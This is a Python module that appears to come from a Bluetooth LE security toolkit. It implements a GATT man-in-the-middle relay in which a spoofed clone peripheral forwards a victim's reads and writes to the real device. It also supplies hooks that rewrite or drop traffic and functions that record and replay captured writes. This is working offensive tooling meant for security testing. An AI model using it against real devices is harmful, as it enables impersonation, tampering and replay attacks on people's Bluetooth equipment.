"""GATT MITM relay core (A-4 / M-1) — the transport-agnostic relay brain.

A :class:`GattRelay` sits between a **downstream victim** (the served clone peripheral — the
gatt-server honeypot advertising the target's spoofed BD_ADDR) and an **upstream real target**
(an LE central connection to the genuine device). Every ATT operation the victim performs on the
decoy is forwarded to the real device, every upstream notification is pushed back down to a
subscribed victim, and each operation is captured to the honeypot event bus **and** an in-memory
transcript (persisted replay / export land in M-3 / M-4).

The engine is deliberately **pure and duck-typed**: it drives any *upstream* exposing
``read`` / ``write`` / ``subscribe`` and pushes downstream through registered notifier callables,
so it unit-tests against fakes with no BlueZ, D-Bus, or controller. The live wiring — the central
connection and the relay-backed served characteristics — lives in :mod:`bleep.modes.mitm` and
:class:`bleep.modes.gatt_server._RelayChar`; live validation is operator-run on two controllers.

Sources / prior art:
- BTLEJuice (https://github.com/DigitalSecurity/btlejuice) — the clone-peripheral + central-relay
  MITM model this mirrors.
"""
from __future__ import annotations

from typing import Callable, Iterable, List, Optional

from bleep.core.log import print_and_log, LOG__DEBUG

# Operation origin (who initiated the relayed op), recorded on every transcript/bus entry.
ORIGIN_VICTIM = "victim"   # read / write — the victim central drove it (flows victim -> target)
ORIGIN_TARGET = "target"   # notify / indicate — the real target drove it (flows target -> victim)

# Relay op phases a hook may intercept.
PHASE_READ = "read"
PHASE_WRITE = "write"
PHASE_NOTIFY = "notify"


class Decision:
    """A hook's verdict on one relayed operation (M-2, A-5).

    ``pass`` — leave the op unchanged; ``replace`` — substitute ``value`` and keep going; ``drop`` —
    do not forward the op. Use the :data:`PASS` singleton / :func:`REPLACE` / :func:`DROP` helpers.
    """

    __slots__ = ("action", "value")

    def __init__(self, action: str, value: Optional[bytes] = None):
        self.action = action
        self.value = None if value is None else bytes(value)


PASS = Decision("pass")


def REPLACE(value) -> Decision:
    return Decision("replace", bytes(value))


def DROP() -> Decision:
    return Decision("drop")


# A hook: ``hook(phase, uuid, value, peer) -> Decision | None`` (None == pass).
Hook = Callable[[str, str, bytes, Optional[str]], Optional[Decision]]


class UpstreamTarget:
    """Adapt a live ``device_le`` into the minimal interface :class:`GattRelay` drives.

    Thin and side-effect-free beyond the three BlueZ calls, so the engine stays testable against a
    fake while the real relay drives an enumerated LE central connection.
    """

    def __init__(self, device):
        self._dev = device

    def read(self, uuid: str) -> bytes:
        return bytes(self._dev.read_characteristic(uuid))

    def write(self, uuid: str, value: bytes, *, without_response: bool = False) -> None:
        self._dev.write_characteristic(uuid, bytes(value), without_response=without_response)

    def subscribe(self, uuid: str, callback: Callable[[bytes], None]) -> None:
        self._dev.enable_notifications(uuid, callback)


class GattRelay:
    """Route ATT operations between the served clone (victim) and the real target.

    Parameters
    ----------
    upstream
        Object exposing ``read(uuid) -> bytes``, ``write(uuid, value, *, without_response)`` and
        ``subscribe(uuid, callback)`` — normally an :class:`UpstreamTarget` wrapping a live
        ``device_le`` (unit tests pass a fake).
    adapter, target_mac
        Recorded on every capture entry (the serving adapter and the real target's address).
    event_log
        When True (default), each op is also appended to the honeypot event bus
        (``log_event("gatt-mitm", …)``). Best-effort: a logging failure never breaks the relay.
    """

    def __init__(self, upstream, *, adapter: Optional[str] = None,
                 target_mac: Optional[str] = None, event_log: bool = True,
                 transcript_path: Optional[str] = None):
        self._up = upstream
        self.adapter = adapter
        self.target_mac = target_mac
        self._event_log = event_log
        # M-3: when set, every captured op is also streamed to this file as one JSON line
        # (crash-safe, replayable by `mitm replay`).
        self._transcript_path = transcript_path
        # uuid (lower) -> downstream notifier (a served _RelayChar.send_notification), set as each
        # relay characteristic is built; consulted when an upstream notification arrives.
        self._downstream: dict[str, Callable[[bytes], None]] = {}
        # Ordered record of every relayed op — the source for M-3 replay / M-4 export.
        self.transcript: List[dict] = []
        # M-2: ordered intercept hooks applied before an op is forwarded (modify / drop / log).
        self._hooks: List[Hook] = []

    # -- intercept hooks (M-2 / A-5) ----------------------------------------

    def add_hook(self, hook: Hook) -> None:
        """Register an intercept hook; hooks run in registration order on every relayed op."""
        self._hooks.append(hook)

    def _apply_hooks(self, phase: str, uuid: str, value: bytes,
                     peer: Optional[str]):
        """Run the hooks for *phase*; return ``(forward, value)``.

        ``forward`` is False when a hook DROPs the op; otherwise *value* is the (possibly rewritten)
        payload to forward. A hook that raises is logged and skipped — one bad hook never breaks the
        relay.
        """
        cur = bytes(value)
        for hook in self._hooks:
            try:
                decision = hook(phase, uuid, cur, peer)
            except Exception as exc:  # noqa: BLE001 — a hook must never break the relay
                print_and_log(f"[mitm] intercept hook error on {phase} {uuid} ({exc}); skipping",
                              LOG__DEBUG)
                continue
            if not decision or decision.action == "pass":
                continue
            if decision.action == "drop":
                return False, cur
            if decision.action == "replace":
                cur = bytes(decision.value)
        return True, cur

    def _capture_outcome(self, kind: str, uuid: str, peer: Optional[str], original: bytes,
                         final: bytes, origin: str, *, dropped: bool, **extra) -> None:
        """Capture a relayed op, recording whether a hook dropped or modified it."""
        if dropped:
            self._capture(kind, uuid, peer, original, origin, dropped=True, **extra)
        elif final != original:
            self._capture(kind, uuid, peer, final, origin, modified=True,
                          original_hex=original.hex(), **extra)
        else:
            self._capture(kind, uuid, peer, final, origin, **extra)

    # -- downstream registration (served clone side) ------------------------

    def register_downstream(self, uuid: str, notifier: Callable[[bytes], None]) -> None:
        """Bind a served characteristic's notifier so upstream notifications reach the victim."""
        self._downstream[uuid.lower()] = notifier

    # -- victim -> target (reads / writes) ----------------------------------

    def relay_read(self, uuid: str, peer: Optional[str] = None) -> bytes:
        """Fetch *uuid* live from the real target, apply intercept hooks, and return the bytes.

        An upstream failure is captured (``read_error``) and re-raised so the served characteristic
        surfaces a failed read to the victim rather than a fabricated value. A hook may rewrite the
        value the victim sees, or DROP it (the victim then reads empty).
        """
        try:
            value = bytes(self._up.read(uuid))
        except Exception as exc:  # noqa: BLE001 — capture then surface to the victim
            self._capture("read_error", uuid, peer, b"", ORIGIN_VICTIM, error=str(exc))
            raise
        forward, final = self._apply_hooks(PHASE_READ, uuid, value, peer)
        # A dropped read returns empty to the victim; capture the target's real value we withheld.
        self._capture_outcome("read", uuid, peer, value, final, ORIGIN_VICTIM, dropped=not forward)
        return final if forward else b""

    def relay_write(self, uuid: str, value: bytes, peer: Optional[str] = None,
                    *, without_response: bool = False) -> None:
        """Apply intercept hooks, then forward a victim's write to the real target.

        A hook may rewrite the value written to the target, or DROP the write (the target never sees
        it). The captured op records the modification / drop.
        """
        raw = bytes(value)
        forward, final = self._apply_hooks(PHASE_WRITE, uuid, raw, peer)
        self._capture_outcome("write", uuid, peer, raw, final, ORIGIN_VICTIM,
                              dropped=not forward, without_response=bool(without_response))
        if forward:
            self._up.write(uuid, final, without_response=without_response)

    # -- target -> victim (notifications) -----------------------------------

    def bind_upstream_notifications(self, uuids: Iterable[str]) -> None:
        """Subscribe to each *uuid*'s notifications on the real target, relaying them downstream.

        Best-effort per characteristic: a target that refuses a subscribe is logged and skipped so
        one un-subscribable characteristic cannot abort the whole relay.
        """
        for uuid in uuids:
            try:
                self._up.subscribe(uuid, self._make_notify_handler(uuid))
            except Exception as exc:  # noqa: BLE001 — one bad subscribe must not abort the relay
                print_and_log(f"[mitm] upstream subscribe {uuid} failed ({exc}); skipping",
                              LOG__DEBUG)

    def _make_notify_handler(self, uuid: str) -> Callable[[bytes], None]:
        # Bind *uuid* at definition time so each characteristic's callback keeps its own UUID.
        return lambda value: self._on_upstream_notify(uuid, value)

    def _on_upstream_notify(self, uuid: str, value) -> None:
        raw = bytes(value)
        forward, final = self._apply_hooks(PHASE_NOTIFY, uuid, raw, self.target_mac)
        self._capture_outcome("notify", uuid, self.target_mac, raw, final, ORIGIN_TARGET,
                              dropped=not forward)
        if not forward:
            return
        notifier = self._downstream.get(uuid.lower())
        if notifier is not None:
            # Push to the victim; a downstream push failure (victim not subscribed, gone) is
            # best-effort — the op is already captured.
            try:
                notifier(final)
            except Exception as exc:  # noqa: BLE001
                print_and_log(f"[mitm] downstream notify {uuid} failed ({exc})", LOG__DEBUG)

    # -- capture ------------------------------------------------------------

    def _capture(self, kind: str, uuid: str, peer: Optional[str], value: bytes,
                 origin: str, **extra) -> None:
        from bleep.core.time_utils import utc_now_iso
        rec = {"ts": utc_now_iso(), "kind": kind, "origin": origin,
               "char_uuid": uuid, "peer": peer, "value_hex": bytes(value).hex(), **extra}
        self.transcript.append(rec)
        if self._transcript_path:
            try:  # best-effort streaming record — a write failure never breaks the relay
                import json
                with open(self._transcript_path, "a", encoding="utf-8") as fh:
                    fh.write(json.dumps(rec) + "\n")
            except Exception:  # noqa: BLE001
                pass
        if not self._event_log:
            return
        try:  # best-effort: the relay must never fail on logging (mirrors _emit_honeypot_event)
            from bleep.core.event_log import log_event
            log_event("gatt-mitm", kind, peer_mac=peer, adapter=self.adapter,
                      detail={"char_uuid": uuid, "origin": origin,
                              "value_hex": bytes(value).hex(), **extra})
        except Exception:  # noqa: BLE001
            pass


# ---------------------------------------------------------------------------
# Declarative intercept rules (M-2 / A-5) — build hooks from simple specs
# ---------------------------------------------------------------------------

def rewrite_hook(uuid: str, new_value: bytes,
                 phases: Iterable[str] = (PHASE_WRITE,)) -> Hook:
    """A hook that REPLACEs matching ops on *uuid* with *new_value* (writes by default)."""
    want = uuid.lower()
    phase_set = set(phases)
    payload = bytes(new_value)

    def _hook(phase, c_uuid, value, peer):
        if phase in phase_set and c_uuid.lower() == want:
            return REPLACE(payload)
        return None

    return _hook


def block_hook(uuid: str, phases: Iterable[str]) -> Hook:
    """A hook that DROPs matching ops on *uuid* for the given *phases*."""
    want = uuid.lower()
    phase_set = set(phases)

    def _hook(phase, c_uuid, value, peer):
        if phase in phase_set and c_uuid.lower() == want:
            return DROP()
        return None

    return _hook


def build_hooks_from_specs(*, rewrite: Iterable[str] = (), block_write: Iterable[str] = (),
                           drop_notify: Iterable[str] = ()) -> List[Hook]:
    """Build intercept hooks from CLI-style specs (used by ``mitm relay``).

    - *rewrite*: ``"UUID=HEX"`` strings — replace writes to UUID with HEX.
    - *block_write*: UUIDs whose writes are dropped (never reach the target).
    - *drop_notify*: UUIDs whose notifications are dropped (never reach the victim).

    A malformed ``rewrite`` spec (no ``=`` or bad hex) raises ``ValueError`` so the operator sees the
    typo rather than silently serving an un-hooked relay.
    """
    hooks: List[Hook] = []
    for spec in rewrite:
        if "=" not in spec:
            raise ValueError(f"--rewrite must be UUID=HEX, got {spec!r}")
        uuid, _, hexval = spec.partition("=")
        hooks.append(rewrite_hook(uuid.strip(), bytes.fromhex(hexval.strip()),
                                  phases=(PHASE_WRITE,)))
    for uuid in block_write:
        hooks.append(block_hook(uuid.strip(), (PHASE_WRITE,)))
    for uuid in drop_notify:
        hooks.append(block_hook(uuid.strip(), (PHASE_NOTIFY,)))
    return hooks


# ---------------------------------------------------------------------------
# Transcript record / replay (M-3 / A-6)
# ---------------------------------------------------------------------------

def load_transcript(path: str) -> List[dict]:
    """Load a streamed relay transcript (one JSON op per line). Blank/corrupt lines are skipped."""
    import json
    out: List[dict] = []
    with open(path, encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if not line:
                continue
            try:
                out.append(json.loads(line))
            except ValueError:  # a truncated final line from a crash mid-write — skip it
                continue
    return out


def iter_replayable_writes(transcript: Iterable[dict], *, skip_dropped: bool = True):
    """Yield the forward-able ``write`` ops from a transcript (reads/notifications are not replayable).

    Dropped writes (blocked by an intercept hook) are skipped by default — they were deliberately
    withheld from the target, so replaying them would contradict the capture.
    """
    for rec in transcript:
        if rec.get("kind") != "write":
            continue
        if skip_dropped and rec.get("dropped"):
            continue
        yield rec


def replay_transcript_writes(transcript: Iterable[dict], device, *,
                             skip_dropped: bool = True) -> dict:
    """Replay a transcript's captured writes against *device* (a connected ``device_le``).

    Returns ``{"sent", "failed", "results": [(uuid, ok, error)]}``. The replayed value is the
    captured ``value_hex`` (the value actually forwarded to the target — i.e. post-rewrite).
    """
    sent = failed = 0
    results = []
    for rec in iter_replayable_writes(transcript, skip_dropped=skip_dropped):
        uuid = rec.get("char_uuid")
        try:
            value = bytes.fromhex(rec.get("value_hex") or "")
            device.write_characteristic(uuid, value,
                                        without_response=bool(rec.get("without_response")))
            sent += 1
            results.append((uuid, True, None))
        except Exception as exc:  # noqa: BLE001 — one failed write must not abort the replay
            failed += 1
            results.append((uuid, False, str(exc)))
    return {"sent": sent, "failed": failed, "results": results}


# ---------------------------------------------------------------------------
# Transcript export (M-4 / A-7) — render a captured session for an operator
# ---------------------------------------------------------------------------

EXPORT_FORMATS = ("text", "json", "hexii")


def _op_annotations(rec: dict) -> str:
    """Compact flags for one op: dropped / modified(original) / write-without-response."""
    parts = []
    if rec.get("dropped"):
        parts.append("DROPPED")
    if rec.get("modified"):
        parts.append(f"MODIFIED(was {rec.get('original_hex', '')})")
    if rec.get("without_response"):
        parts.append("wnr")
    if rec.get("error"):
        parts.append(f"error={rec['error']}")
    return (" [" + ", ".join(parts) + "]") if parts else ""


def render_transcript(transcript: List[dict], fmt: str = "text") -> str:
    """Render a captured relay transcript as ``text``, ``json``, or ``hexii`` (read-only export)."""
    if fmt == "json":
        import json
        return json.dumps(transcript, indent=2)

    from bleep.modes.debug_utils import hexdump
    lines = []
    for rec in transcript:
        head = (f"{rec.get('ts', '')}  {rec.get('origin', ''):>6}  {rec.get('kind', ''):<11}  "
                f"{rec.get('char_uuid', '')}")
        annot = _op_annotations(rec)
        if fmt == "hexii":
            lines.append(head + annot)
            value = bytes.fromhex(rec.get("value_hex") or "")
            if value:
                lines.append(hexdump(value))
        else:  # text
            lines.append(f"{head}  {rec.get('value_hex', '')}{annot}")
    return "\n".join(lines)
